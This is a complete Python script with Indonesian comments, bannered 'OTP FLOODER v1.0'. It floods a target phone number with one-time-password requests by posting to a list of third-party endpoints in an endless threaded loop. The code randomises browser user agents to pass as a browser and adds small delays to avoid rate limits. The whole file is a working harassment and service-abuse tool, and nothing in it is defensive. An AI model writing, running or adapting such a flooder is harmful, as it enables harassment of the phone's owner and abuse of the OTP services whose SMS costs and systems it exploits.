import requests
import threading
import time
import random
from colorama import Fore, init
from fake_useragent import UserAgent

# Setup warna
init(autoreset=True)
ua = UserAgent()

class OTPFlood:
    def __init__(self):
        # Baca semua endpoint dari file endpoints.txt
        with open('endpoints.txt', 'r') as f:
            self.endpoints = [line.strip() for line in f if line.strip()]
        self.success = 0
        self.failed = 0
    
    def send(self, url, nomor):
        # Header biar kelihatan seperti browser
        headers = {
            'User-Agent': ua.random,
            'Content-Type': 'application/json'
        }
        
        # Beberapa variasi payload (banyak API beda format)
        payloads = [
            {'phone': nomor},
            {'mobile': nomor},
            {'no': nomor},
            {'phoneNumber': nomor},
            {'msisdn': nomor},
            {'username': nomor}
        ]
        
        try:
            for payload in payloads:
                try:
                    r = requests.post(url, data=payload, headers=headers, timeout=5)
                    if r.status_code in [200, 201, 202, 204]:
                        print(Fore.GREEN + f"[+] {url}")
                        self.success += 1
                        return
                except:
                    pass
            # Kalo semua payload gagal tapi koneksi jalan
            print(Fore.YELLOW + f"[?] {url} → maybe failed")
            self.failed += 1
        except Exception as e:
            print(Fore.RED + f"[-] {url} → error")
            self.failed += 1
    
    def flood(self, nomor):
        nomor = nomor.strip()
        
        # Tampilan awal
        print(Fore.CYAN + "\n" + "="*50)
        print(Fore.CYAN + f"[+] Target: {nomor}")
        print(Fore.CYAN + f"[+] Total Endpoint: {len(self.endpoints)}")
        print(Fore.CYAN + "="*50 + "\n")
        
        # Loop terus menerus (flood)
        while True:
            for url in self.endpoints:
                # Kirim request pakai thread biar cepat
                t = threading.Thread(target=self.send, args=(url, nomor))
                t.start()
                time.sleep(0.05)  # Jeda kecil biar nggak kena rate limit
            
            # Info setelah satu putaran selesai
            print(Fore.MAGENTA + f"\n[✓] 1 putaran selesai.")
            print(Fore.MAGENTA + f"[✓] Berhasil: {self.success} | Gagal: {self.failed}")
            print(Fore.CYAN + f"[*] Tunggu 30 detik sebelum putaran berikutnya...\n")
            time.sleep(30)

# === PROGRAM UTAMA ===
if __name__ == "__main__":
    # Banner
    print(Fore.RED + """
    ╔═══════════════════════════════════╗
    ║      OTP FLOODER v1.0            ║
    ║   Premium Hub X DeepSeek         ║
    ╚═══════════════════════════════════╝
    """)
    
    # Minta input nomor target
    target = input(Fore.WHITE + "[?] Masukkan nomor target (contoh: 089508226367): ")
    
    # Jalankan flood
    bot = OTPFlood()
    bot.flood(target)
